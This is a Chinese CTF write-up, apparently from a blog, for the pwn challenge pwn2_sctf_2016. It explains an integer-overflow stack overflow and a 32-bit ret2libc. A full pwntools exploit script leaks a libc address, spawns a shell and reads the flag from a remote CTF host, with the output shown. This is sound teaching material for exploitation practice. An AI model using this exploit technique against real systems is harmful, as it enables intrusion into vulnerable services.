---
title: pwn2_sctf_2016 题解
tags:
  - CTF
  - 平台：CTF2
  - 题解
  - pwn
  - 栈溢出
  - 整数溢出
  - 格式化字符串
  - ret2libc
categories:
  - - CTF题解
    - Pwn
date: 2026-12-07 12:10:00
---


# pwn2_sctf_2016 题解

## 0x00 题目元数据

| 项目 | 信息 |
| --- | --- |
| 来源 | Pwn2（SCTF 2016） |
| Arch | `i386-32-little` |
| RELRO | `Partial RELRO` |
| Stack（Canary） | `No canary found` |
| NX | `NX enabled` |
| PIE | `No PIE (0x8048000)` |
| Stripped | `No` |
| libc | 2.23-0ubuntu11（Ubuntu 16.04，libc6-i386） |
| 远端 | `8bf1204a5d9df73b1219c36d.tcp-ctf2.dasctf.com:9999`（TLS，SNI=host） |

## 0x01 漏洞点

`vuln` 让用户自己决定读多少字节，再用 `get_n` 读：

```c
char buf[0x2c];                    // [ebp-0x2c]

puts("How many bytes do you want me to read?");
__isoc99_scanf("%d", &n);
if (n > 0x20)  puts("too large!");   // int 判断，负数能绕过去
get_n(buf, n);                        // n 按 unsigned 使用
printf("You said: %s", buf);
```

`n` 用一个负数（比如 `-1`）传进去，`get_n` 里拿到的是 `0xffffffff` 级别的 unsigned 长度，长度检查失效，`buf` 直接溢出。偏移 **0x30**。

`get_n` 是逐字节 `getchar` 循环：

```asm
call getchar
cmp byte ptr [ebp-0xd], 0     ; 遇到 \x00 就停
je  done
cmp byte_ptr [ebp-0xd], 0xa   ; 遇到 \n 也停
```

这个细节后面会坑到我们。

## 0x02 利用思路

程序没有 `system`，走 ret2libc。泄露点用 `printf`：把返回地址改成 `printf@plt`，参数调度成程序里现成的 `"You said: %s"` 格式串（`0x80486f8`）和 `printf@got`，就能把 GOT 里的 printf 地址打出来。

```text
a * 0x30 + printf@plt + main + "You said: %s" + printf@got
```

第二轮把返回地址换成 `system`，参数 `/bin/sh`。

远程 `printf` 低 12 位是 `0x020`，对应 Ubuntu 16.04 官方 `libc6-i386` **2.23-0ubuntu11**：`printf 0x49020 / system 0x3a940 / /bin/sh 0x15902b`。

两个坑：

1. `vuln` 在 ROP 之前自己会 `printf("You said: %s", buf)` 一次，所以 `"You said:"` 会出现两遍，第一遍是回显，第二遍才是泄露。
2. `get_n` 遇到 `\x00` 立刻停止读入。`system` 的假返回地址**不能填 0**，否则 payload 在这里就被截断，`/bin/sh` 根本写不进栈。改填 `main`（`0x080485b8`）这种非零地址即可。

## 0x03 EXP

```python
#!/usr/bin/env python3
from pwn import *

context(arch='i386', os='linux', log_level='info')
e = ELF('./pwn')
libc = ELF('./libc.so.6')          # libc6-i386 2.23-0ubuntu11

io = remote('8bf1204a5d9df73b1219c36d.tcp-ctf2.dasctf.com', 9999,
            ssl=True, sni='8bf1204a5d9df73b1219c36d.tcp-ctf2.dasctf.com')

MAIN = 0x80485b8
FMT = 0x80486f8            # "You said: %s"

# ---------- 第一轮：printf("You said: %s", printf@got) 泄露 ----------
io.sendlineafter(b'read?', b'-1')
io.sendlineafter(b'data!', b'a' * 0x30 + p32(e.plt['printf']) + p32(MAIN)
                  + p32(FMT) + p32(e.got['printf']))

io.recvuntil(b'You said: ')          # vuln 自己先打印一次 buf 内容
io.recvuntil(b'You said: ')          # ROP 里那次才是泄露
printf_leak = u32(io.recvn(4))
libc_base = printf_leak - libc.symbols['printf']
assert libc_base & 0xfff == 0

# ---------- 第二轮：system("/bin/sh") ----------
binsh = libc_base + next(libc.search(b'/bin/sh'))
system = libc_base + libc.symbols['system']

io.sendlineafter(b'read?', b'-1')
io.sendlineafter(b'data!', b'a' * 0x30 + p32(system) + p32(MAIN) + p32(binsh))

io.sendline(b'id; cat /flag')
print(io.recvall(timeout=5).decode('latin-1', 'ignore'))
```

## 0x04 结果

```
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
CTF2{5f1cae5a-13b8-4496-af3d-bd9e923992be}
```

## 0x05 小结

- 长度检查用有符号 `int`、实际使用按 `unsigned`，是整数溢出的典型写法，输入 `-1` 就过了。
- 32 位下 `printf` 的参数按栈顺序排，ROP 时把格式串和 GOT 地址依次摆好就行。
- `get_n` 逐字节读到 `\x00` 就停，payload 里不能混进空字节——假返回地址填 0 是最容易踩的坑。
